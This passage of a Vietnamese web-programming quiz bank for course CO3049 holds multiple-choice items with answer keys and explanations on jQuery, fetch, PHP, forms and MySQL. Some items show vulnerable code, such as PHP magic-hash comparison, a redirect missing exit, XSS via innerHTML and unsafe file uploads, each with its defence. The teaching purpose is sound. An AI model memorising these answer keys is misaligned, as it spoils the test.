        "`document.querySelectorAll('#list li').forEach(el => el.onclick = ...);`",
        "`$('#list').on('click', 'li', function() { ... });`",
        "`$('#list li').click(function() { ... });`"
      ],
      "key": [
        2
      ],
      "source": "Chapter 6 - DOM - AJAX - Jquery.pdf",
      "why": "Event Delegation gắn trình lắng nghe vào phần tử cha tĩnh `#list` với bộ lọc con `'li'` thông qua `.on('click', 'li', handler)`, nhờ cơ chế event bubbling nên bắt được cả phần tử sinh động về sau."
    },
    {
      "section": "4.3 Thư viện jQuery",
      "q": "Những phương thức nào sau đây thuộc nhóm AJAX của jQuery? (Chọn nhiều đáp án đúng)",
      "options": [
        "`$('#box').css('color', 'red')`",
        "`$.post(url, data, callback)`",
        "`$.ajax({ url: ..., method: 'POST', data: ... })`",
        "`$.get(url, callback)`"
      ],
      "key": [
        1,
        2,
        3
      ],
      "source": "Chapter 6 - DOM - AJAX - Jquery.pdf",
      "why": "`$.ajax()`, `$.get()`, `$.post()` là các hàm gửi yêu cầu AJAX bất đồng bộ trong jQuery; còn `.css()` chỉ dùng để đọc/thay đổi thuộc tính CSS của phần tử DOM."
    },
    {
      "section": "4.1 Bài tập nâng cao · Event Delegation cho Dynamic DOM",
      "q": "Một danh sách `<ul id=\"todo-list\">` liên tục được thêm các phần tử `<li class=\"item\"><button class=\"del\"><span>Xóa</span></button></li>` bằng AJAX sau khi trang đã load. Cách xử lý sự kiện xóa nào sau đây hoạt động chính xác cho cả phần tử mới thêm lẫn trường hợp người dùng click trúng thẻ `<span>` bên trong nút?",
      "options": [
        "Gọi `document.querySelectorAll('.del').forEach(btn => btn.addEventListener('click', handleDelete))` một lần trong `DOMContentLoaded`.",
        "Gắn listener trên `#todo-list` và kiểm tra `if (e.target.classList.contains('del'))`.",
        "Gắn listener trên `#todo-list`, dùng `const btn = e.target.closest('.del')`; nếu `btn` tồn tại thì xử lý xóa `btn.closest('.item')`.",
        "Gắn listener trên `#todo-list` và kiểm tra `e.currentTarget.classList.contains('del')`."
      ],
      "key": [
        2
      ],
      "source": "CO3049 · Bài tập nâng cao · Chương 4",
      "why": "Gắn trực tiếp lên `.del` lúc `DOMContentLoaded` sẽ bỏ sót node thêm mới sau này. Nếu chỉ kiểm tra `e.target.classList.contains('del')`, khi click vào `<span>Xóa</span>` thì `e.target` là `<span>` nên điều kiện sai. Dùng Event Delegation trên `#todo-list` kết hợp `e.target.closest('.del')` vừa xử lý được phần tử động vừa bắt đúng phần tử cha gần nhất.",
      "level": "advanced"
    },
    {
      "section": "4.2 Bài tập nâng cao · Fetch API Error Handling Trap",
      "q": "Đoạn code gọi API sau gặp lỗi logic khi backend trả về `HTTP 404 Not Found` với body `{\"error\": \"Not found\"}`:\n```js\nfetch('/api/users/999')\n  .then(res => res.json())\n  .then(data => console.log('OK:', data))\n  .catch(err => console.error('ERR:', err));\n```\nĐiều gì xảy ra trong thực tế và cách sửa đúng là gì?",
      "options": [
        "Promise bị reject ngay khi nhận mã `404`, nhảy thẳng vào `.catch()` in `ERR:`.",
        "`fetch()` KHÔNG reject Promise với mã lỗi HTTP `404`/`500` (chỉ reject khi lỗi mạng/CORS). Đoạn code sẽ chạy vào `.then()` và in `OK: { error: 'Not found' }`. Cần kiểm tra `if (!res.ok) throw new Error(res.status)` trước khi parse.",
        "`res.json()` tự động ném ngoại lệ khi `res.status >= 400`.",
        "Cần thêm tùy chọn `{ rejectOnHttpError: true }` vào tham số thứ 2 của `fetch()`."
      ],
      "key": [
        1
      ],
      "source": "CO3049 · Bài tập nâng cao · Chương 4",
      "why": "Đây là bẫy kinh điển của `fetch()`: Promise chỉ reject khi mất mạng, DNS fail hoặc bị chặn bởi CORS. Mọi response có mã `4xx`/`5xx` vẫn resolve bình thường với `res.ok === false`. Vì vậy luôn phải kiểm tra `if (!res.ok) throw new Error(...)`.",
      "level": "advanced"
    },
    {
      "section": "4.3 Bài tập nâng cao · Async/Await Parallel vs Sequential",
      "q": "Giả sử `fetchProfile()` mất 400ms và `fetchOrders()` mất 600ms (hai API độc lập nhau). So sánh tổng thời gian chờ của hai hàm:\n```js\nasync function f1() {\n  const p = await fetchProfile();\n  const o = await fetchOrders();\n  return [p, o];\n}\nasync function f2() {\n  return Promise.all([fetchProfile(), fetchOrders()]);\n}\n```\nNhận định nào sau đây là chính xác?",
      "options": [
        "Cả `f1()` và `f2()` đều mất khoảng `600ms` vì JavaScript tự động song song hóa các dòng `await` độc lập.",
        "`f1()` mất khoảng `1000ms` (tuần tự), còn `f2()` mất khoảng `600ms` (chạy đồng thời). Lưu ý trong `f2()`, nếu một trong hai Promise bị reject thì `Promise.all` lập tức reject.",
        "`f1()` mất khoảng `1000ms`, còn `f2()` mất khoảng `400ms` vì `Promise.all` trả về ngay khi tác vụ nhanh nhất hoàn thành.",
        "`f2()` không trả về Promise nên không thể dùng `await f2()`."
      ],
      "key": [
        1
      ],
      "source": "CO3049 · Bài tập nâng cao · Chương 4",
      "why": "Trong `f1()`, `fetchOrders()` chỉ bắt đầu sau khi `fetchProfile()` xong nên tốn `400 + 600 = 1000ms`. Trong `f2()`, cả hai request được gửi đi đồng thời nên chỉ tốn `max(400, 600) = 600ms`, và `Promise.all` có cơ chế fail-fast (reject ngay nếu có 1 promise reject; muốn lấy kết quả từng cái dù có lỗi thì dùng `Promise.allSettled`).",
      "level": "advanced"
    },
    {
      "section": "4.4 Bài tập nâng cao · DOM Performance & XSS Prevention",
      "q": "Khi render 2.000 dòng bình luận của người dùng vào bảng DOM, những kỹ thuật nào sau đây giúp vừa tránh lỗ hổng XSS vừa tối ưu hiệu năng (giảm Layout Thrashing / Reflow)? (Chọn tất cả đáp án đúng)",
      "options": [
        "Dùng `element.textContent = comment.body` thay vì `element.innerHTML = comment.body` khi hiển thị văn bản người dùng nhập.",
        "Tạo các node con vào một `DocumentFragment` ngoài DOM rồi chỉ gọi `container.appendChild(fragment)` một lần duy nhất.",
        "Tránh xen kẽ đọc thuộc tính layout (`offsetHeight`, `getBoundingClientRect()`) và ghi style (`style.height`) bên trong cùng một vòng lặp.",
        "Nối chuỗi `container.innerHTML += '<div>' + comment.body + '</div>'` trong vòng lặp 2.000 lần vì trình duyệt tự tối ưu hóa và tự escape HTML."
      ],
      "key": [
        0,
        1,
        2
      ],
      "source": "CO3049 · Bài tập nâng cao · Chương 4",
      "why": "`textContent` tự động coi dữ liệu là chuỗi thuần (chống XSS). `DocumentFragment` gom các thay đổi để chỉ trigger reflow 1 lần. Đọc-ghi layout xen kẽ trong vòng lặp gây Forced Synchronous Layout (Layout Thrashing). Còn `innerHTML += ...` trong vòng lặp vừa gây XSS nghiêm trọng vừa ép trình duyệt parse lại toàn bộ DOM cũ 2.000 lần ($O(n^2)$).",
      "level": "advanced"
    },
    {
      "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
      "q": "Đoạn mã PHP sau xuất ra kết quả gì?\n```php\n<?php\n$a = \"10\";\n$b = 10;\necho $a == $b ? \"Y\" : \"N\";\n?>\n```",
      "options": [
        "Lỗi biên dịch vì khác kiểu dữ liệu",
        "`Undefined`",
        "`N`",
        "`Y`"
      ],
      "key": [
        3
      ],
      "source": "WebPretype_251F_VNese__official.pdf & Chapter 4 - Introduction to PHP.pdf",
      "why": "Toán tử `==` trong PHP thực hiện so sánh lỏng (loose comparison) có ép kiểu ngầm, nên chuỗi số `\"10\"` bằng số nguyên `10` → in ra `Y`. Nếu dùng `===` thì kết quả mới là `N`."
    },
    {
      "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
      "q": "Đoạn mã PHP sau xuất ra màn hình giá trị nào?\n```php\n<?php\n$x = \"10.5\";\n$y = (int)$x;\necho $y;\n?>\n```",
      "options": [
        "`0`",
        "`10.5`",
        "`10`",
        "`11`"
      ],
      "key": [
        2
      ],
      "source": "WebPretype_251F_VNese__official.pdf",
      "why": "Ép kiểu tường minh `(int)\"10.5\"` trong PHP cắt bỏ phần thập phân (truncate về 0), cho ra số nguyên `10`."
    },
    {
      "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
      "q": "Trong PHP, sự khác biệt chính giữa chuỗi đặt trong dấu nháy đơn (`'...'`) và dấu nháy kép (`\"...\"`) là gì?",
      "options": [
        "Nháy kép nội suy (parse) tên biến như `\"Hello $name\"` và các ký tự thoát như `\\n`, `\\t`; nháy đơn hiển thị nguyên văn chuỗi (trừ `\\'` và `\\\\`).",
        "Nháy đơn chạy trên trình duyệt, còn nháy kép chạy trên máy chủ.",
        "Nháy kép không thể chứa dấu cách, còn nháy đơn có thể chứa dấu cách.",
        "Nháy đơn chỉ dùng cho 1 ký tự duy nhất như trong C/Java, còn nháy kép dùng cho chuỗi nhiều ký tự."
      ],
      "key": [
        0
      ],
      "source": "Chapter 4 - Introduction to PHP.pdf",
      "why": "Trong PHP, `'Hello $name'` in ra đúng chữ `$name`, còn `\"Hello $name\"` thay thế `$name` bằng giá trị của biến và diễn giải các escape sequences (`\\n`, `\\r`, `\\t`)."
    },
    {
      "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
      "q": "Xét quy tắc về biến và toán tử trong PHP, những phát biểu nào sau đây là ĐÚNG? (Chọn nhiều đáp án đúng)",
      "options": [
        "Mọi tên biến trong PHP đều bắt đầu bằng ký tự `$` và có phân biệt chữ hoa – chữ thường (`$x` khác `$X`).",
        "Toán tử nối chuỗi trong PHP là dấu chấm (`.`), không phải dấu cộng (`+`).",
        "Mã PHP được thực thi trên Web Server (server-side) và trả về HTML/JSON/văn bản cho trình duyệt; người dùng không thấy mã nguồn PHP khi View Source.",
        "Tên biến trong PHP có thể bắt đầu bằng chữ số, ví dụ `$1st_name`."
      ],
      "key": [
        0,
        1,
        2
      ],
      "source": "Chapter 4 - Introduction to PHP.pdf & Note.txt",
      "why": "Tên biến PHP bắt đầu bằng `$`, theo sau là chữ cái hoặc `_` (không được bắt đầu bằng số), phân biệt hoa thường. PHP dùng `.` để nối chuỗi và chạy hoàn toàn phía server."
    },
    {
      "section": "5.1 Cú pháp PHP, Biến & Kiểu dữ liệu",
      "q": "So sánh câu lệnh `echo` và `print` trong PHP, phát biểu nào là ĐÚNG?",
      "options": [
        "`print` nhanh hơn `echo` và có thể in trực tiếp cấu trúc mảng lồng nhau.",
        "`echo` không có giá trị trả về và có thể nhận nhiều tham số cách nhau bởi dấu phẩy; `print` luôn trả về giá trị `1` nên có thể dùng trong biểu thức.",
        "`echo` chỉ in số, còn `print` chỉ in chuỗi.",
        "`echo` bắt buộc phải viết có dấu ngoặc đơn `echo(...)`, còn `print` không được dùng ngoặc đơn."
      ],
      "key": [
        1
      ],
      "source": "Chapter 4 - Introduction to PHP.pdf",
      "why": "Cả `echo` và `print` đều là cấu trúc ngôn ngữ (language constructs), không bắt buộc dấu ngoặc; `echo` không trả về giá trị và nhận nhiều tham số, còn `print` trả về `1` và chỉ nhận 1 tham số."
    },
    {
      "section": "5.2 Mảng, Hàm & Nhúng tệp",
      "q": "Trong PHP, điều gì xảy ra khi dùng `require('config.php')` mà tệp `config.php` không tồn tại?",
      "options": [
        "Chỉ phát sinh cảnh báo (Warning) và kịch bản tiếp tục chạy các dòng lệnh phía sau.",
        "Phát sinh lỗi nghiêm trọng (Fatal Error) và dừng thực thi toàn bộ kịch bản PHP ngay lập tức.",
        "Trình duyệt tự động bỏ qua và hiển thị trang bình thường không có lỗi.",
        "PHP âm thầm tạo mới một tệp `config.php` rỗng rồi chạy tiếp."
      ],
      "key": [
        1
      ],
      "source": "WebPretype_251F_VNese__official.pdf & Chapter 5 - PHP and MySQL.pdf",
      "why": "Đây là điểm khác biệt kinh điển: `include` chỉ sinh Warning và chạy tiếp, còn `require` sinh Fatal Error và dừng script ngay. Các biến thể `include_once`/`require_once` đảm bảo tệp chỉ được nạp duy nhất 1 lần."
    },
    {
      "section": "5.2 Mảng, Hàm & Nhúng tệp",
      "q": "Cho mảng kết hợp (Associative Array) trong PHP:\n```php\n$scores = [\"An\" => 8, \"Binh\" => 9];\nforeach ($scores as $k => $v) {\n  echo \"$k:$v \";\n}\n```\nKết quả in ra là gì?",
      "options": [
        "`0:8 1:9 `",
        "`8:An 9:Binh `",
        "Lỗi cú pháp vì mảng kết hợp không dùng được với `foreach`",
        "`An:8 Binh:9 `"
      ],
      "key": [
        3
      ],
      "source": "Chapter 4 - Introduction to PHP.pdf",
      "why": "Trong `foreach ($arr as $key => $value)`, `$k` nhận lần lượt các khóa `\"An\"`, `\"Binh\"` và `$v` nhận giá trị tương ứng `8`, `9`."
    },
    {
      "section": "5.2 Mảng, Hàm & Nhúng tệp",
      "q": "Khi gỡ lỗi (debug) trong PHP, sự khác biệt giữa `var_dump($x)` và `print_r($x)` là gì?",
      "options": [
        "`print_r()` chỉ dùng cho số nguyên, còn `var_dump()` chỉ dùng cho mảng.",
        "`var_dump()` tự động xóa biến sau khi in.",
        "`var_dump()` hiển thị chi tiết cả kiểu dữ liệu, độ dài chuỗi/mảng và giá trị (kể cả `bool`, `null`); `print_r()` hiển thị gọn hơn dạng dễ đọc nhưng không nêu rõ kiểu dữ liệu và không phân biệt rõ `false`/`null`.",
        "`print_r()` dừng thực thi chương trình ngay sau khi in."
      ],
      "key": [
        2
      ],
      "source": "Chapter 4 - Introduction to PHP.pdf",
      "why": "`var_dump()` cung cấp thông tin đầy đủ về kiểu dữ liệu và độ dài (ví dụ `string(5) \"hello\"`, `bool(false)`), rất hữu ích khi debug các lỗi ép kiểu trong PHP."
    },
    {
      "section": "5.2 Mảng, Hàm & Nhúng tệp",
      "q": "Đoạn mã PHP sau đây gặp vấn đề gì về phạm vi biến (Variable Scope)?\n```php\n<?php\n$tax = 0.1;\nfunction calc($price) {\n  return $price * $tax;\n}\necho calc(100);\n?>\n```",
      "options": [
        "Hàm `calc()` không thể trả về số thực.",
        "Biến `$tax` bên trong hàm không tự truy cập được biến toàn cục `$tax` bên ngoài; cần khai báo `global $tax;` (hoặc dùng `$GLOBALS['tax']` / truyền qua tham số).",
        "Kết quả luôn in ra `10` vì mọi biến bên ngoài tự động truy cập được trong hàm giống JavaScript.",
        "PHP không cho phép tên biến trùng với tên tham số."
      ],
      "key": [
        1
      ],
      "source": "Chapter 4 - Introduction to PHP.pdf",
      "why": "Khác với JavaScript, biến toàn cục trong PHP KHÔNG tự động nhìn thấy bên trong thân hàm; phải dùng từ khóa `global $tax;` hoặc truyền vào làm tham số (khuyến khích truyền tham số)."
    },
    {
      "section": "5.3 Xử lý Form & Superglobals",
      "q": "Trong PHP, các biến siêu toàn cục (Superglobals) nào sau đây tồn tại sẵn và có thể truy cập ở mọi phạm vi mà không cần từ khóa `global`? (Chọn nhiều đáp án đúng)",
      "options": [
        "`$_SESSION` và `$_COOKIE`",
        "`$_GET` và `$_POST`",
        "`$_MYSQL` và `$_HTML`",
        "`$_SERVER` và `$_FILES`"
      ],
      "key": [
        0,
        1,
        3
      ],
      "source": "Chapter 4 - Introduction to PHP.pdf",
      "why": "Các PHP Superglobals chuẩn gồm `$GLOBALS`, `$_SERVER`, `$_REQUEST`, `$_POST`, `$_GET`, `$_FILES`, `$_ENV`, `$_COOKIE`, `$_SESSION`. Không có `$_MYSQL` hay `$_HTML`."
    },
    {
      "section": "5.3 Xử lý Form & Superglobals",
      "q": "So sánh hai hàm `isset($v)` và `empty($v)` trong PHP khi `$v = 0;` (hoặc `$v = \"0\";`):",
      "options": [
        "`isset($v)` trả về `true`, còn `empty($v)` trả về `false`.",
        "Cả `isset($v)` và `empty($v)` đều trả về `false`.",
        "`isset($v)` trả về `false`, còn `empty($v)` trả về `true`.",
        "`isset($v)` trả về `true` (vì biến đã khai báo và khác `null`), còn `empty($v)` trả về `true` (vì `0` và `\"0\"` được xem là giá trị rỗng/falsy)."
      ],
      "key": [
        3
      ],
      "source": "Chapter 4 - Introduction to PHP.pdf",
      "why": "`isset()` chỉ kiểm tra biến tồn tại và không phải `null`. Trong khi đó `empty()` trả về `true` cho `\"\"`, `0`, `\"0\"`, `0.0`, `null`, `false`, `[]` và biến chưa khai báo."
    },
    {
      "section": "5.3 Xử lý Form & Superglobals",
      "q": "Tại sao trong bài tập lớn và hệ thống web thực tế, việc kiểm tra hợp lệ dữ liệu (Input Validation) ở phía **Server (PHP)** là **bắt buộc**, ngay cả khi đã kiểm tra bằng HTML5 và JavaScript ở phía Client?",
      "options": [
        "Vì kẻ tấn công có thể tắt JavaScript, sửa DOM bằng DevTools hoặc gửi trực tiếp HTTP Request giả mạo (qua cURL/Postman) bỏ qua hoàn toàn kiểm tra phía trình duyệt.",
        "Vì trình duyệt hiện đại không hỗ trợ kiểm tra thuộc tính `required` và `pattern` của HTML5.",
        "Vì máy chủ PHP không thể nhận dữ liệu nếu chưa tắt JavaScript ở client.",
        "Vì JavaScript không thể kiểm tra độ dài chuỗi hoặc biểu thức chính quy (Regex)."
      ],
      "key": [
        0
      ],
      "source": "Note.txt & Web Security.pdf",
      "why": "Client-side validation chỉ phục vụ trải nghiệm người dùng (UX) để phản hồi nhanh; Server-side validation là tuyến phòng thủ bảo mật bắt buộc vì mọi dữ liệu từ client đều có thể bị giả mạo."
    },
    {
      "section": "5.3 Xử lý Form & Superglobals",
      "q": "Khi so sánh hai phương thức gửi dữ liệu form `GET` và `POST` trong PHP, những phát biểu nào sau đây là ĐÚNG? (Chọn nhiều đáp án đúng)",
      "options": [
        "`GET` bị giới hạn độ dài URL tùy theo trình duyệt và máy chủ web.",
        "`POST` tự động mã hóa toàn bộ nội dung trên đường truyền mạng nên không cần dùng HTTPS.",
        "`POST` phù hợp cho dữ liệu nhạy cảm (mật khẩu, đăng nhập), dữ liệu lớn hoặc upload tệp vì tham số nằm trong body HTTP Request chứ không lộ trên URL và lịch sử trình duyệt.",
        "`GET` phù hợp cho tìm kiếm, lọc và phân trang vì URL chứa tham số có thể lưu dấu trang (bookmark) và chia sẻ dễ dàng."
      ],
      "key": [
        0,
        2,
        3
      ],
      "source": "Chapter 4 - Introduction to PHP.pdf & WebPretype_251F_VNese__official.pdf",
      "why": "`POST` không hề tự mã hóa đường truyền (vẫn là văn bản rõ nếu đi qua HTTP thường — muốn mã hóa bắt buộc phải dùng HTTPS/TLS)."
    },
    {
      "section": "5.1 Bài tập nâng cao · PHP Type Juggling & Loose Comparison",
      "q": "Xét đoạn mã xác thực token trong PHP:\n```php\n$storedHash = '0e462097431906509019562988736854';\n$inputHash  = '0e830400451993494058024219903391';\nif ($storedHash == $inputHash) {\n    echo 'AUTHENTICATED';\n}\n```\nĐiều gì xảy ra và cách phòng tránh chuẩn trong PHP là gì?",
      "options": [
        "Không in gì cả vì hai chuỗi khác nhau về ký tự.",
        "In ra `AUTHENTICATED` vì toán tử `==` ép kiểu cả hai chuỗi bắt đầu bằng `0e` và toàn chữ số sang số thực `0.0` (scientific notation). Phải dùng `===` hoặc `hash_equals()` để so sánh chuỗi/hash an toàn.",
        "Gây `TypeError` vì PHP không cho phép dùng `==` với chuỗi hex.",
        "Chỉ xảy ra lỗi khi dùng `===`, còn `==` so sánh từng byte an toàn."
      ],
      "key": [
        1
      ],
      "source": "CO3049 · Bài tập nâng cao · Chương 5",
      "why": "Đây là lỗ hổng PHP Magic Hashes (Type Juggling): hai chuỗi dạng `0e<digits>` khi so sánh lỏng `==` bị ép sang số `0 × 10^n = 0`, dẫn đến `0 == 0` là `true`. Để khắc phục cần so sánh nghiêm ngặt `===`, và với mật khẩu/HMAC/token phải dùng `hash_equals()` để chống cả timing attack.",
      "level": "advanced"
    },
    {
      "section": "5.2 Bài tập nâng cao · PHP Headers Already Sent & Redirect Bug",
      "q": "Xét file `admin.php` sau:\n```php\n<?php\nsession_start();\necho '<!-- checking auth -->';\nif (!isset($_SESSION['is_admin'])) {\n    header('Location: /login.php');\n}\necho 'SECRET_ADMIN_DATA';\n```\nGiả sử `output_buffering = Off` và người dùng chưa đăng nhập truy cập `admin.php`. Hai lỗi nghiêm trọng nào xảy ra?",
      "options": [
        "Không có lỗi nào, trình duyệt chuyển sang `/login.php` và không thấy dữ liệu bí mật.",
        "PHP chỉ cảnh báo `session_start()` phải đặt sau `echo`, nhưng `header()` vẫn hoạt động bình thường.",
        "Thứ nhất, `echo` trước `header()` gây lỗi `Cannot modify header information - headers already sent`. Thứ hai, thiếu `exit;` sau `header('Location: ...')` khiến PHP vẫn tiếp tục thực thi và trả về `SECRET_ADMIN_DATA` trong response body.",
        "`header('Location: ...')` tự động dừng script ngay lập tức nên `SECRET_ADMIN_DATA` không bao giờ bị lộ."
      ],
      "key": [
        2
      ],
      "source": "CO3049 · Bài tập nâng cao · Chương 5",
      "why": "HTTP header phải được gửi trước bất kỳ byte body nào (kể cả khoảng trắng hoặc BOM trước `<?php`) khi không bật output buffering. Quan trọng hơn, `header('Location: ...')` KHÔNG dừng thực thi PHP — ngay cả khi redirect thành công, một client dùng `curl` không follow redirect vẫn đọc được `SECRET_ADMIN_DATA` nếu lập trình viên quên `exit;`.",
      "level": "advanced"
    },
    {
      "section": "5.3 Bài tập nâng cao · PHP File Upload Security & Include",
      "q": "Khi xây dựng tính năng upload ảnh đại diện bằng PHP (`$_FILES['avatar']`), những biện pháp bảo mật nào sau đây là ĐÚNG và CẦN THIẾT để ngăn chặn tấn công Remote Code Execution (Web Shell)? (Chọn tất cả đáp án đúng)",
      "options": [
        "Chỉ kiểm tra `$_FILES['avatar']['type'] === 'image/jpeg'` là đủ an toàn vì giá trị này do PHP tự đọc từ nội dung file.",
        "Kiểm tra MIME thực sự từ magic bytes bằng `finfo_file()` (hoặc tái mã hóa ảnh bằng GD/Imagick) kết hợp whitelist phần mở rộng cho phép.",
        "Đổi tên file thành tên ngẫu nhiên (ví dụ `bin2hex(random_bytes(16)) . '.jpg'`) thay vì tin tưởng `$_FILES['avatar']['name']` để tránh Path Traversal và double extension (`shell.php.jpg`).",
        "Lưu thư mục upload ngoài webroot hoặc vô hiệu hóa thực thi PHP trong thư mục upload (ví dụ `php_flag engine off` / cấu hình Nginx)."
      ],
      "key": [
        1,
        2,
        3
      ],
      "source": "CO3049 · Bài tập nâng cao · Chương 5",
      "why": "`$_FILES['avatar']['type']` lấy trực tiếp từ header `Content-Type` do client gửi lên nên kẻ tấn công dễ dàng giả mạo thành `image/jpeg` cho file `.php`. Phòng thủ đúng chiều sâu gồm: kiểm tra magic bytes/re-encode ảnh, đổi sang tên ngẫu nhiên với extension theo whitelist, và chặn thực thi script trong thư mục chứa file upload.",
      "level": "advanced"
    },
    {
      "section": "6.1 SQL cơ bản & Truy vấn đa bảng",
      "q": "Hàm tổng hợp (aggregate function) nào trong SQL dùng để trả về tổng số dòng thỏa mãn một điều kiện chỉ định?",
      "options": [
        "`SUM()`",
        "`TOTAL()`",
        "`COUNT()`",
        "`ROWS()`"
      ],
      "key": [
        2
      ],
      "source": "WebPretype_251F_VNese__official.pdf & Chapter 5 - PHP and MySQL.pdf",
      "why": "`COUNT(*)` hoặc `COUNT(column)` đếm số bản ghi; `SUM()` tính tổng giá trị số của một cột."
    },
    {
      "section": "6.1 SQL cơ bản & Truy vấn đa bảng",
      "q": "Trong SQL, sự khác biệt giữa mệnh đề `WHERE` và `HAVING` là gì?",
      "options": [
        "Không có sự khác biệt nào; `HAVING` chỉ là tên viết tắt của `WHERE`.",
        "`WHERE` lọc từng dòng dữ liệu **trước** khi gom nhóm (`GROUP BY`), còn `HAVING` lọc trên kết quả các nhóm **sau** khi gom nhóm (thường kết hợp với hàm tổng hợp như `COUNT`, `SUM`, `AVG`).",
        "`WHERE` cho phép dùng trực tiếp `COUNT(*) > 5`, còn `HAVING` thì không.",
        "`HAVING` chỉ dùng cho lệnh `DELETE`, còn `WHERE` chỉ dùng cho `SELECT`."
      ],
      "key": [
        1
      ],
      "source": "Chapter 5 - PHP and MySQL.pdf",
      "why": "Thứ tự thực thi logic SQL: `FROM` → `WHERE` (lọc dòng) → `GROUP BY` → `HAVING` (lọc nhóm) → `SELECT` → `ORDER BY` → `LIMIT`."
    },
    {
      "section": "6.1 SQL cơ bản & Truy vấn đa bảng",
      "q": "Để thực hiện phân trang phía máy chủ (Server-side Pagination) trong MySQL với mỗi trang hiển thị `10` sản phẩm, câu truy vấn lấy dữ liệu cho **trang thứ 3** cần mệnh đề `LIMIT` nào?",
      "options": [
        "`LIMIT 10 OFFSET 20` (hoặc `LIMIT 20, 10`)",
        "`LIMIT 20 OFFSET 10`",
        "`LIMIT 3, 10`",
        "`LIMIT 10 OFFSET 30` (hoặc `LIMIT 30, 10`)"
      ],
      "key": [
        0
      ],
      "source": "Chapter 5 - PHP and MySQL.pdf & Note.txt",
      "why": "Công thức phân trang: `offset = (page - 1) * page_size`. Với `page = 3`, `page_size = 10` → `offset = (3 - 1) * 10 = 20`, lấy 10 dòng tiếp theo → `LIMIT 10 OFFSET 20` (hay `LIMIT 20, 10`)."
    },
    {
      "section": "6.1 SQL cơ bản & Truy vấn đa bảng",
      "q": "Khi kết hợp bảng `customers` (khách hàng) và bảng `orders` (đơn hàng), nếu muốn liệt kê **tất cả** khách hàng kể cả những người chưa từng đặt đơn hàng nào, ta dùng phép nối nào?",
      "options": [
        "`customers INNER JOIN orders ON customers.id = orders.customer_id`",
        "`customers CROSS JOIN orders`",
        "`customers LEFT JOIN orders ON customers.id = orders.customer_id`",
        "`customers RIGHT JOIN orders ON customers.id = orders.customer_id`"
      ],
      "key": [
        2
      ],
      "source": "Chapter 5 - PHP and MySQL.pdf",
      "why": "`LEFT JOIN` giữ lại toàn bộ bản ghi của bảng bên trái (`customers`), điền `NULL` vào các cột của bảng `orders` nếu khách hàng chưa có đơn hàng tương ứng."
    },
    {
      "section": "6.2 Kết nối PHP với MySQLi",
      "q": "Theo bài giảng Chương 5 (PHP và MySQL), quy trình chuẩn 4 bước để thao tác với cơ sở dữ liệu MySQL từ PHP là gì?",
      "options": [
        "1) Biên dịch tệp `.sql` → 2) Tải toàn bộ CSDL về trình duyệt → 3) Chạy JavaScript lọc dữ liệu → 4) Lưu vào `localStorage`.",
        "1) Kết nối tới máy chủ MySQL → 2) Chọn cơ sở dữ liệu (có thể truyền ngay khi kết nối) → 3) Thực thi truy vấn SQL và xử lý kết quả → 4) Giải phóng kết quả & đóng kết nối.",
        "1) Tạo bảng HTML → 2) Khởi tạo Session → 3) Gửi Cookie → 4) Đóng trình duyệt.",
        "1) Đóng kết nối → 2) Gửi truy vấn → 3) Mở kết nối → 4) Xóa bảng."
      ],
      "key": [
        1
      ],
      "source": "Chapter 5 - PHP and MySQL.pdf & Note.txt",
      "why": "Note.txt (Day 8) nhấn mạnh 4 bước: Kết nối, Chọn DB, Chạy truy vấn & xử lý kết quả, và Đóng kết nối (`mysqli_close`) để tránh tiêu tốn tài nguyên máy chủ."
    },
    {
      "section": "6.2 Kết nối PHP với MySQLi",
      "q": "So sánh hai hàm `mysqli_fetch_assoc($result)` và `mysqli_fetch_row($result)` khi duyệt tập kết quả `SELECT id, name, price FROM products` trong PHP:",
      "options": [
        "`mysqli_fetch_assoc()` trả về mảng kết hợp với khóa là tên cột (`$row['name']`); `mysqli_fetch_row()` trả về mảng chỉ số nguyên bắt đầu từ 0 (`$row[1]`).",
        "Cả hai hàm đều trả về chuỗi JSON.",
        "`mysqli_fetch_assoc()` chỉ dùng cho câu lệnh `INSERT`, còn `mysqli_fetch_row()` dùng cho `SELECT`.",
        "`mysqli_fetch_row()` trả về toàn bộ các dòng cùng lúc, còn `mysqli_fetch_assoc()` chỉ trả về 1 cột."
      ],
      "key": [
        0
      ],
      "source": "Chapter 5 - PHP and MySQL.pdf & WebPretype_251F_VNese__official.pdf",
      "why": "`mysqli_fetch_assoc()` cho mảng kết hợp theo tên cột (dễ đọc, không vỡ khi đổi thứ tự cột); `mysqli_fetch_row()` cho mảng chỉ số 0, 1, 2...; `mysqli_fetch_array()` mặc định trả về cả hai."
    },
    {
      "section": "6.2 Kết nối PHP với MySQLi",
      "q": "Sự khác biệt giữa `mysqli_num_rows($result)` và `mysqli_affected_rows($conn)` trong PHP MySQLi là gì?",
      "options": [
        "`mysqli_affected_rows()` chỉ dùng khi câu truy vấn bị lỗi.",
        "Cả hai hàm đều nhận vào tham số `$result` và trả về cùng một giá trị.",
        "`mysqli_num_rows($result)` đếm số dòng trả về từ câu truy vấn `SELECT`; `mysqli_affected_rows($conn)` đếm số dòng bị tác động bởi câu lệnh `INSERT`, `UPDATE`, `DELETE` gần nhất.",
        "`mysqli_num_rows()` đếm số bảng trong cơ sở dữ liệu; `mysqli_affected_rows()` đếm số cột trong bảng."
      ],
      "key": [
        2
      ],
      "source": "Chapter 5 - PHP and MySQL.pdf",
      "why": "`mysqli_num_rows()` hoạt động trên đối tượng kết quả của `SELECT`, còn `mysqli_affected_rows()` hoạt động trên kết nối `$conn` cho các thao tác ghi (`INSERT`/`UPDATE`/`DELETE`)."
    },
    {
      "section": "6.2 Kết nối PHP với MySQLi",
      "q": "Khi gọi `mysqli_query($conn, $sql)` trong PHP, giá trị trả về của hàm này đối với câu lệnh `SELECT` thành công và `INSERT` thành công lần lượt là gì?",
      "options": [
        "Đều trả về trực tiếp một mảng hai chiều PHP chứa dữ liệu.",
        "Trả về số nguyên là số dòng bị ảnh hưởng cho cả hai loại câu lệnh.",
        "Trả về chuỗi SQL đã được biên dịch.",
        "Trả về đối tượng `mysqli_result` cho `SELECT` và giá trị boolean `true` cho `INSERT` (nếu lỗi đều trả về `false`)."
      ],
      "key": [
        3
      ],
      "source": "Chapter 5 - PHP and MySQL.pdf",
      "why": "`mysqli_query()` trả về một `mysqli_result` object (result pointer) cho `SELECT`/`SHOW`, trả về `true` cho `INSERT`/`UPDATE`/`DELETE` thành công, và `false` khi truy vấn thất bại."
    },
    {
      "section": "6.2 Kết nối PHP với MySQLi",
